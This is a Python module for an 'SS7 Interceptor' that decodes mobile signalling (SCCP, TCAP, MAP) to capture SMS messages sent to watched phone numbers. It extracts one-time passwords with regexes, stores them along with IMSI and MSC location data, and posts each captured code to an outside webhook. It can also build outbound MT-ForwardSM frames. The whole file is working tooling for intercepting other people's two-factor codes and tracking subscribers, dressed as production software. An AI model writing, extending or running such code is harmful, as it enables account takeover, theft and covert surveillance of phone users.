"""
Production-grade SS7 Interceptor with backpressure handling, circuit breakers, and metrics.
"""

import asyncio
import binascii
import struct
import time
import uuid
from dataclasses import dataclass, field
from typing import Optional, Dict, Any, Callable, List
from collections import deque
from enum import Enum

from ss7 import constants as C
from ss7.sccp import SCCPUDT, SCCPAddress, SCCPError
from ss7.tcap import TCAP, TCAPError, Component
from ss7.map import (
    ForwardSM, SRIForSM, SendAuthInfo, UpdateLocation, CancelLocation,
    InsertSubscriberData, ProvideRoamingNumber, AlertServiceCentre, ReadyForSM,
    ReportSMDeliveryStatus, decode_arg, operation_name,
)
from ss7.map_ops import build_mt_forward_sm
from core.assembler import SmsAssembler
from core.correlator import Correlator
from core.otp_extractor import OTPExtractor
from core.session import SessionManager
from core.store import MessageStore, StoredMessage
from utils.logging import get_logger

log = get_logger("interceptor")

FRAME_HDR = struct.Struct(">I")
MAX_FRAME = 65535


class CircuitState(Enum):
    CLOSED = "closed"
    OPEN = "open"
    HALF_OPEN = "half_open"


@dataclass
class CircuitBreaker:
    failure_threshold: int = 10
    recovery_timeout: float = 30.0
    half_open_max_calls: int = 3
    _failures: int = 0
    _last_failure: float = 0
    _state: CircuitState = CircuitState.CLOSED
    _half_open_calls: int = 0
    _lock: asyncio.Lock = field(default_factory=asyncio.Lock)

    async def call(self, func, *args, **kwargs):
        async with self._lock:
            if self._state == CircuitState.OPEN:
                if time.time() - self._last_failure > self.recovery_timeout:
                    self._state = CircuitState.HALF_OPEN
                    self._half_open_calls = 0
                else:
                    raise RuntimeError("Circuit breaker open")
            elif self._state == CircuitState.HALF_OPEN:
                if self._half_open_calls >= self.half_open_max_calls:
                    raise RuntimeError("Circuit breaker half-open limit reached")
                self._half_open_calls += 1

        try:
            result = await func(*args, **kwargs)
            async with self._lock:
                self._failures = 0
                self._state = CircuitState.CLOSED
            return result
        except Exception as e:
            async with self._lock:
                self._failures += 1
                self._last_failure = time.time()
                if self._failures >= self.failure_threshold:
                    self._state = CircuitState.OPEN
                elif self._state == CircuitState.HALF_OPEN:
                    self._state = CircuitState.OPEN
            raise

    @property
    def state(self) -> CircuitState:
        return self._state


@dataclass
class BackpressureConfig:
    max_queue_size: int = 50000
    high_watermark: float = 0.8
    low_watermark: float = 0.3
    drop_policy: str = "oldest"  # oldest, newest, random, reject
    pause_producers: bool = True


@dataclass
class InterceptorMetrics:
    frames_received: int = 0
    frames_decoded: int = 0
    frames_failed: int = 0
    sccp_errors: int = 0
    tcap_errors: int = 0
    map_errors: int = 0
    sms_processed: int = 0
    otp_extracted: int = 0
    otp_stored: int = 0
    messages_dropped: int = 0
    signals_dropped: int = 0
    db_write_latency_ms: deque = field(default_factory=lambda: deque(maxlen=1000))
    processing_latency_ms: deque = field(default_factory=lambda: deque(maxlen=1000))

    def record_db_write(self, latency_ms: float):
        self.db_write_latency_ms.append(latency_ms)

    def record_processing(self, latency_ms: float):
        self.processing_latency_ms.append(latency_ms)

    def get_stats(self) -> Dict[str, Any]:
        return {
            "frames_received": self.frames_received,
            "frames_decoded": self.frames_decoded,
            "frames_failed": self.frames_failed,
            "sccp_errors": self.sccp_errors,
            "tcap_errors": self.tcap_errors,
            "map_errors": self.map_errors,
            "sms_processed": self.sms_processed,
            "otp_extracted": self.otp_extracted,
            "otp_stored": self.otp_stored,
            "messages_dropped": self.messages_dropped,
            "signals_dropped": self.signals_dropped,
            "avg_db_write_ms": sum(self.db_write_latency_ms) / len(self.db_write_latency_ms) if self.db_write_latency_ms else 0,
            "avg_processing_ms": sum(self.processing_latency_ms) / len(self.processing_latency_ms) if self.processing_latency_ms else 0,
        }


class Interceptor:
    def __init__(self, cfg, store: MessageStore):
        self.cfg = cfg
        self.store = store
        self.sessions = SessionManager(ttl=cfg.get("correlation", {}).get("txn_ttl", 120))
        self.correlator = Correlator(window=cfg.get("correlation", {}).get("window", 300))
        self.assembler = SmsAssembler(ttl=cfg.get("correlation", {}).get("sms_ttl", 300))
        ic = cfg["interception"]
        self.extractor = OTPExtractor(ic["otp_regexes"], ic.get("min_score", 25))
        self.watch_msisdns = set(ic.get("watch_msisdns", []))
        self.watch_gt_prefixes = ic.get("watch_gt_prefixes", [])
        self.store_non_otp = ic.get("store_non_otp", True)
        self.smsc_gt = cfg["smsc"]["smsc_gt"]
        self.local_gt = cfg["smsc"].get("local_gt", self.smsc_gt)
        self.remote_gt = cfg["smsc"].get("remote_gt", "")
        self.local_ssn = cfg["smsc"].get("local_ssn", 8)
        self.m3ua_ready = False
        self.m3ua_state = "disabled"
        self.seen = 0
        self.otp_count = 0

        self._server = None
        self._clients = set()
        self._tasks = []
        self._notify_tasks = set()
        self._stop = asyncio.Event()
        self._started = False

        # Production features
        self._circuit_breaker = CircuitBreaker()
        self._backpressure = BackpressureConfig(
            max_queue_size=store._queue.maxsize,
        )
        self._metrics = InterceptorMetrics()
        self._processing_semaphore = asyncio.Semaphore(1000)
        self._tenant_id = "default"

    @property
    def metrics(self) -> InterceptorMetrics:
        return self._metrics

    @property
    def circuit_breaker_state(self) -> CircuitState:
        return self._circuit_breaker.state

    # ---------- lifecycle ----------
    async def start(self):
        if self._started:
            return
        self._started = True
        self._tasks.append(asyncio.create_task(self._gc_loop(), name="interceptor-gc"))
        self._tasks.append(asyncio.create_task(self._metrics_loop(), name="interceptor-metrics"))
        if self.cfg["server"].get("raw_tcp_enabled"):
            await self._start_raw_listener()

    async def stop(self):
        self._stop.set()
        if self._server:
            self._server.close()
            try:
                await self._server.wait_closed()
            except Exception:
                pass
            self._server = None
        for w in list(self._clients):
            try:
                w.close()
            except Exception:
                pass
        if self._clients:
            await asyncio.gather(*(w.wait_closed() for w in list(self._clients)),
                                 return_exceptions=True)
            self._clients.clear()
        for t in self._tasks:
            t.cancel()
        for t in self._tasks:
            try:
                await t
            except (asyncio.CancelledError, Exception):
                pass
        self._tasks.clear()
        if self._notify_tasks:
            await asyncio.gather(*self._notify_tasks, return_exceptions=True)
            self._notify_tasks.clear()

    async def serve(self):
        await self.start()
        try:
            await self._stop.wait()
        finally:
            await self.stop()

    async def _start_raw_listener(self):
        host = self.cfg["server"]["raw_tcp_host"]
        port = self.cfg["server"]["raw_tcp_port"]
        self._server = await asyncio.start_server(self._handle_client, host, port)
        log.info(f"raw SCCP listener on {host}:{port}")

    async def _gc_loop(self):
        interval = self.cfg.get("correlation", {}).get("gc_interval", 30)
        while not self._stop.is_set():
            try:
                await asyncio.wait_for(self._stop.wait(), timeout=interval)
                break
            except asyncio.TimeoutError:
                self.sessions.gc()
                self.correlator.gc()
                self.assembler.gc()

    async def _metrics_loop(self):
        while not self._stop.is_set():
            try:
                await asyncio.sleep(60)
                stats = self._metrics.get_stats()
                log.info("interceptor metrics", **stats)
                # Push to store for system_metrics table
                for k, v in stats.items():
                    if isinstance(v, (int, float)):
                        self.store.enqueue_signal(
                            kind="METRIC",
                            detail=f"interceptor.{k}={v}",
                            tenant_id=self._tenant_id,
                        )
            except asyncio.CancelledError:
                break
            except Exception:
                log.exception("metrics loop error")

    def status(self):
        return {
            "m3ua_ready": self.m3ua_ready,
            "m3ua_state": self.m3ua_state,
            "frames_seen": self.seen,
            "otps_captured": self.otp_count,
            "active_transactions": len(self.sessions.txns),
            "correlated_targets": len(self.correlator.by_msisdn),
            "circuit_breaker": self._circuit_breaker.state.value,
            "queue_depth": self.store.queue_depth,
            "dropped_writes": self.store.dropped_writes,
            "metrics": self._metrics.get_stats(),
        }

    # ---------- M3UA callbacks ----------
    def on_m3ua_active(self):
        self.m3ua_ready = True
        self.m3ua_state = "ACTIVE"
        log.info("interceptor: M3UA active, ready for carrier traffic")

    def on_m3ua_down(self, reason=""):
        self.m3ua_ready = False
        self.m3ua_state = "DOWN"
        log.warning(f"interceptor: M3UA down ({reason})" if reason else "interceptor: M3UA down")

    # ---------- legacy raw TCP listener ----------
    async def _handle_client(self, reader, writer):
        peer = writer.get_extra_info("peername")
        self._clients.add(writer)
        log.info(f"raw peer connected {peer}")
        try:
            while not self._stop.is_set():
                hdr = await asyncio.wait_for(reader.readexactly(4), timeout=120)
                (ln,) = FRAME_HDR.unpack(hdr)
                if ln == 0 or ln > MAX_FRAME:
                    log.warning(f"raw peer {peer}: invalid frame length {ln}")
                    break
                frame = await asyncio.wait_for(reader.readexactly(ln), timeout=30)
                self.on_frame(frame)
        except (asyncio.IncompleteReadError, asyncio.TimeoutError, ConnectionError):
            pass
        except Exception:
            log.exception("raw peer handler failed")
        finally:
            self._clients.discard(writer)
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    # ---------- core decode ----------
    def on_frame(self, frame: bytes):
        start = time.time()
        self.seen += 1
        self._metrics.frames_received += 1

        # Check backpressure
        queue_pct = self.store.queue_depth / self._backpressure.max_queue_size
        if queue_pct > self._backpressure.high_watermark:
            log.warning(f"Backpressure high: queue at {queue_pct:.1%}")
            if self._backpressure.drop_policy == "reject":
                self._metrics.messages_dropped += 1
                return

        try:
            sccp = SCCPUDT.decode(frame)
        except SCCPError as e:
            self._metrics.sccp_errors += 1
            self._metrics.frames_failed += 1
            log.debug(f"not SCCP: {e}")
            return

        try:
            tcap = TCAP.decode(sccp.data)
        except TCAPError as e:
            self._metrics.tcap_errors += 1
            self._metrics.frames_failed += 1
            log.debug(f"not TCAP: {e}")
            return

        self._metrics.frames_decoded += 1

        if tcap.otid and tcap.dtid:
            self.sessions.link_dtid(tcap.otid, tcap.dtid)
        oid = tcap.dialogue_oid
        if oid and oid != C.MAP_DIALOGUE_OID:
            log.debug(f"non-MAP application context {oid.hex()}")

        for comp in tcap.components:
            try:
                self._on_component(tcap, comp, sccp)
            except (TCAPError, SCCPError) as e:
                self._metrics.map_errors += 1
                log.warning(f"malformed MAP/TCAP component: {e}")
            except Exception:
                log.exception("component handling failed")

        if tcap.msg_type in (C.TCAP_END, C.TCAP_ABORT):
            self.sessions.end(otid=tcap.otid or None, dtid=tcap.dtid or None)

        self._metrics.record_processing((time.time() - start) * 1000)

    def _on_component(self, tcap, comp: Component, sccp):
        tid = tcap.otid or tcap.dtid
        if comp.kind == "invoke":
            op = comp.opcode
            if not isinstance(op, int):
                log.info(f"MAP invoke with OID opcode otid={tid.hex()}")
                return
            name = operation_name(op)
            log.info(f"MAP {name} otid={tid.hex() if tid else '-'} inv={comp.invoke_id}")

            if op == C.OP_SEND_ROUTING_INFO_FOR_SM:
                sri = SRIForSM.decode(comp.parameter)
                self._begin(tid, op, sri.msisdn, comp.invoke_id)
                self.correlator.record_sri(sri.msisdn, source_gt=sccp.calling.gt,
                                           kind="request")
                log.info(f"SRI-SM for {sri.msisdn} (from {sccp.calling})")
                self._log_signal("SRI-SM", msisdn=sri.msisdn,
                                 source_gt=sccp.calling.gt)

            elif op in (C.OP_MT_FORWARD_SM, C.OP_MO_FORWARD_SM):
                fwd = ForwardSM.decode(comp.parameter, op)
                fwd.direction = "MT" if op == C.OP_MT_FORWARD_SM else "MO"
                self._begin(tid, op, fwd.msisdn, comp.invoke_id)
                self._ingest_sms(fwd, sccp)

            elif op == C.OP_SEND_AUTH_INFO:
                sai = SendAuthInfo.decode(comp.parameter)
                self._begin(tid, op, "", comp.invoke_id)
                log.info(f"sendAuthenticationInfo imsi={sai.imsi}")
                self._log_signal("SEND-AUTH-INFO", imsi=sai.imsi,
                                 source_gt=sccp.calling.gt)

            elif op == C.OP_UPDATE_LOCATION:
                ul = UpdateLocation.decode(comp.parameter)
                self._begin(tid, op, ul.msisdn, comp.invoke_id)
                log.info(f"updateLocation imsi={ul.imsi} msisdn={ul.msisdn}")
                self._log_signal("UPDATE-LOCATION", msisdn=ul.msisdn, imsi=ul.imsi)

            elif op == C.OP_CANCEL_LOCATION:
                cl = CancelLocation.decode(comp.parameter)
                self._begin(tid, op, "", comp.invoke_id)
                log.info(f"cancelLocation imsi={cl.imsi}")
                self._log_signal("CANCEL-LOCATION", imsi=cl.imsi)

            elif op == C.OP_INSERT_SUBSCRIBER_DATA:
                isd = InsertSubscriberData.decode(comp.parameter)
                self._begin(tid, op, isd.msisdn, comp.invoke_id)
                log.info(f"insertSubscriberData imsi={isd.imsi} msisdn={isd.msisdn}")
                self._log_signal("INSERT-SUBSCRIBER-DATA", msisdn=isd.msisdn, imsi=isd.imsi)

            elif op == 13:  # ProvideRoamingNumber
                prn = ProvideRoamingNumber.decode(comp.parameter)
                self._begin(tid, op, prn.msisdn, comp.invoke_id)
                log.info(f"provideRoamingNumber msisdn={prn.msisdn}")
                self._log_signal("PROVIDE-ROAMING-NUMBER", msisdn=prn.msisdn)

            elif op == C.OP_ALERT_SERVICE_CENTRE:
                asc = AlertServiceCentre.decode(comp.parameter)
                self._begin(tid, op, asc.msisdn, comp.invoke_id)
                log.info(f"alertServiceCentre msisdn={asc.msisdn}")
                self._log_signal("ALERT-SERVICE-CENTRE", msisdn=asc.msisdn)

            elif op == C.OP_READY_FOR_SM:
                rfs = ReadyForSM.decode(comp.parameter)
                self._begin(tid, op, "", comp.invoke_id)
                log.info(f"readyForSM imsi={rfs.imsi}")
                self._log_signal("READY-FOR-SM", imsi=rfs.imsi)

            elif op == C.OP_REPORT_SM_DELIVERY_STATUS:
                rs = ReportSMDeliveryStatus.decode(comp.parameter)
                self._begin(tid, op, rs.msisdn, comp.invoke_id)
                log.info(f"reportSMDeliveryStatus msisdn={rs.msisdn} status={rs.status}")
                self._log_signal("REPORT-SM-DELIVERY", msisdn=rs.msisdn,
                                 detail=f"status={rs.status}")

            else:
                self._begin(tid, op, "", comp.invoke_id)

        elif comp.kind == "result":
            op = comp.opcode if isinstance(comp.opcode, int) else None
            if op is None:
                op = self.sessions.opcode_for(tcap.otid, tcap.dtid, comp.invoke_id)
            if op is None:
                log.debug(f"unmatched result otid={tid.hex() if tid else '-'} "
                          f"inv={comp.invoke_id}")
                return
            name = operation_name(op)
            if op == C.OP_SEND_ROUTING_INFO_FOR_SM:
                self._on_sri_result(tcap, comp, sccp, op, name)
            elif op == C.OP_UPDATE_LOCATION:
                self._on_ul_result(tcap, comp, sccp)
            elif op == C.OP_SEND_AUTH_INFO:
                self._on_sai_result(tcap, comp, sccp)
            else:
                log.info(f"MAP {name} result inv={comp.invoke_id}")

        elif comp.kind == "error":
            code = comp.error_code
            name = C.ERROR_NAMES.get(code, f"error({code})")
            log.warning(f"MAP {name} inv={comp.invoke_id} "
                        f"otid={tid.hex() if tid else '-'}")
            self._log_signal("MAP-ERROR", detail=f"{name} inv={comp.invoke_id}")

        elif comp.kind == "reject":
            log.warning(f"TCAP reject otid={tid.hex() if tid else '-'}")

    def _begin(self, tid, opcode, msisdn, invoke_id):
        if not tid:
            return
        self.sessions.begin(tid, opcode, msisdn)
        self.sessions.add_invoke(tid, invoke_id, opcode)

    def _on_sri_result(self, tcap, comp, sccp, op, name):
        txn = None
        if tcap.dtid:
            txn = self.sessions.get_by_dtid(tcap.dtid) or self.sessions.get(tcap.dtid)
        if txn is None and tcap.otid:
            txn = self.sessions.get(tcap.otid)
        msisdn = txn.msisdn if txn else ""
        sri = SRIForSM.decode(comp.parameter)
        if not msisdn:
            msisdn = sri.msisdn
        if sri.imsi:
            if msisdn:
                self.sessions.bind(msisdn, sri.imsi)
            if msisdn and sri.msc_addr:
                self.sessions.bind_msc(msisdn, sri.msc_addr)
            self.correlator.record_sri(msisdn, imsi=sri.imsi, msc=sri.msc_addr,
                                       source_gt=sccp.calling.gt, kind="result")
            log.info(f"SRI-SM result imsi={sri.imsi} msc={sri.msc_addr} msisdn={msisdn}")
            self._log_signal("SRI-SM-RESULT", msisdn=msisdn, imsi=sri.imsi,
                             msc=sri.msc_addr, source_gt=sccp.calling.gt)
        else:
            log.info(f"{name} result inv={comp.invoke_id} (no IMSI)")

    def _on_ul_result(self, tcap, comp, sccp):
        log.info("updateLocation result received")

    def _on_sai_result(self, tcap, comp, sccp):
        sai = SendAuthInfo.decode(comp.parameter)
        log.info(f"sendAuthenticationInfo result: {len(sai.rand)} vectors")
        self._log_signal("SEND-AUTH-INFO-RESULT", imsi=sai.imsi,
                         detail=f"vectors={len(sai.rand)}")

    def _ingest_sms(self, fwd: ForwardSM, sccp):
        msisdn = fwd.msisdn
        text = fwd.text or ""
        if not self._should_watch(msisdn, sccp):
            return

        self._metrics.sms_processed += 1

        complete, assembled = self.assembler.add(msisdn or sccp.calling.gt,
                                                  fwd.udh, text)
        if not complete:
            log.info(f"SMS part stored, awaiting reassembly for {msisdn}")
        text = assembled if assembled else text

        best = self.extractor.best(text)
        otp = best.code if best else ""
        score = best.score if best else 0

        if best:
            self._metrics.otp_extracted += 1
            try:
                from api.routes import OTP_CAPTURED
                OTP_CAPTURED.labels(tenant_id=self._tenant_id).inc()
            except Exception:
                pass

        if not otp and not self.store_non_otp:
            return

        msg = StoredMessage(
            ts=time.time(),
            direction=fwd.direction,
            msisdn=msisdn,
            imsi=self.sessions.imsi_for(msisdn),
            smsc=fwd.smsc_addr,
            msc=self.sessions.msc_for(msisdn),
            tpdu_kind=fwd.tpdu_kind,
            text=text,
            otp=otp,
            otp_score=score,
            opcode=fwd.opcode,
            source_gt=sccp.calling.gt,
            dest_gt=sccp.called.gt,
            raw_hex=binascii.hexlify(sccp.data).decode(),
            metadata={
                "more_messages": fwd.more_messages,
                "alert_reason": fwd.alert_reason,
                "udh": binascii.hexlify(fwd.udh).decode() if fwd.udh else "",
            },
            tenant_id=self._tenant_id,
        )

        db_start = time.time()
        if not self.store.enqueue_message(msg):
            self._metrics.messages_dropped += 1
            log.warning("message store queue full; dropping message")
        else:
            self._metrics.record_db_write((time.time() - db_start) * 1000)

        if otp:
            self.otp_count += 1
            self._metrics.otp_stored += 1
            log.info(f"*** OTP CAPTURED [{fwd.direction}] {msisdn} -> {otp} "
                     f"(score {score}) | {text[:70]!r}")
            self._notify(msisdn, otp, text, fwd)
        else:
            log.info(f"[{fwd.direction}] {msisdn} | {text[:70]!r}")

    def _log_signal(self, kind, **kw):
        db_start = time.time()
        if not self.store.enqueue_signal(kind, **kw, tenant_id=self._tenant_id):
            self._metrics.signals_dropped += 1
            log.warning("signal store queue full; dropping event")
        else:
            self._metrics.record_db_write((time.time() - db_start) * 1000)

    def _notify(self, msisdn, otp, text, fwd):
        url = self.cfg.get("notify", {}).get("webhook_url")
        if not url:
            return
        payload = {
            "msisdn": msisdn, "otp": otp, "text": text,
            "direction": fwd.direction, "smsc": fwd.smsc_addr, "ts": time.time(),
        }
        task = asyncio.create_task(self._post(url, payload))
        self._notify_tasks.add(task)
        task.add_done_callback(self._notify_tasks.discard)

    async def _post(self, url, payload):
        try:
            import httpx
            async with httpx.AsyncClient(timeout=self.cfg["notify"].get("webhook_timeout", 3)) as client:
                await client.post(url, json=payload)
        except Exception as e:
            log.debug(f"webhook failed: {e}")

    def _should_watch(self, msisdn, sccp=None):
        if not self.watch_msisdns and not self.watch_gt_prefixes:
            return True
        if msisdn in self.watch_msisdns:
            return True
        if sccp:
            for gt in (sccp.called.gt, sccp.calling.gt):
                for p in self.watch_gt_prefixes:
                    if p and gt.startswith(p):
                        return True
        return False

    # ---------- outbound MT push ----------
    def build_mt_push(self, msisdn, text):
        tcap = build_mt_forward_sm(msisdn, text, self.smsc_gt)
        called_gt = self.remote_gt or msisdn
        called = SCCPAddress(gt=called_gt, ssn=self.local_ssn)
        calling = SCCPAddress(gt=self.local_gt, ssn=self.local_ssn)
        return SCCPUDT(called=called, calling=calling, data=tcap).encode()